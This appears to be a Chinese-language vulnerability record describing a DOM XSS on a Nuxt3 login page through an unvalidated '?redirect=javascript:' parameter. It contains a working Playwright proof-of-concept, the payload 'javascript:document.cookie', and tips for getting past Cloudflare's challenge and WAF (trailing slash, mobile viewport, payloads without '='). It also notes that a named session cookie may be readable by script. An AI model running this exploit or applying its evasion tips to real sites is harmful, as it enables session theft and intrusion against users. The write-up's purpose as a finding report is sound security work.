# Nuxt3 登录页 ?redirect=javascript: → 同源 DOM 脚本执行

## 前置
- Nuxt3 SPA 登录页，URL 形如 `/<lang>/login/`（**带尾斜杠**，否则 CF 直接挑战）。
- chunk 内 sink：`Oe = useUrlSearchParams('history')`，`location.href = Oe.redirect`，无协议/域名白名单。
  （同站「纯开放重定向」变体已单独入库，本条只记脚本执行面，勿重复计分。）
- 移动端视口（390x844 + 移动 UA）：页头返回箭头 `onClick` 才触发；桌面端需登录成功回调或已登录 mounted。
- 浏览器能通过 CF 挑战（真实浏览器自动完成）。

## 步骤
```python
# 依赖: pip install playwright && playwright install chromium
from playwright.sync_api import sync_playwright

T = "https://<target>"; LANG = "/<lang>"
PAY = "javascript:document.cookie"          # 不含 '=' 的表达式，避免被 WAF 403

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-sandbox"])
    ctx = b.new_context(viewport={"width": 390, "height": 844},
        user_agent="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile/15E148")
    pg = ctx.new_page()
    pg.goto(f"{T}{LANG}/login/?redirect={PAY}", wait_until="networkidle", timeout=60000)
    pg.locator("header button").first.click()      # 页头返回箭头
    pg.wait_for_timeout(2500)
    print("URL=", pg.url)
    print("TITLE=", pg.title())
    print("BODY=", pg.inner_text("body")[:200])
    b.close()
```

## 判据
- `javascript:` 表达式被执行，`document` 被表达式返回值替换：`title` 变空、`body.innerText` 是返回值（本例 `panews-language=zh`）。
- 拼接变体 `?redirect=javascript:document.cookie%2B%27x%27` → 返回 `...x`，证明是**表达式求值**而不是把字符串当 URL 显示。
- 对照：`?redirect=/<lang>` 点击后正常同源导航；无参数点击停留登录页。

## 常见失败原因
- 桌面视口 → 返回箭头不渲染，点了没反应。改 390x844 + 移动 UA，或用登录成功回调 / 已登录 mounted 触发。
- 用无尾斜杠的 `/<lang>/login` → CF 403 + `cf-mitigated: challenge`。
- 水合未完成就点击 → 等 `networkidle` 后再点，或额外等 2–3s。
- 载荷被 CF WAF 拦：**含 `=` 的 javascript: 载荷、含外部 URL（fetch / new Image().src / location.assign）的载荷一律 403**；只用不含 `=` 的纯表达式验证执行。

## 影响与边界
- 同源脚本执行；若会话 Cookie（如 `PA-User-Session`）JS 可读，具备会话获取潜力。
- 但完整外带链未完成：WAF 拦掉一切含 `=` / 外部 URL 的载荷。定级 medium（已验证代码执行原语，未完成外带）。
- 仅在受害者点击页头返回箭头（或登录成功回调）时触发，属需交互的 DOM XSS。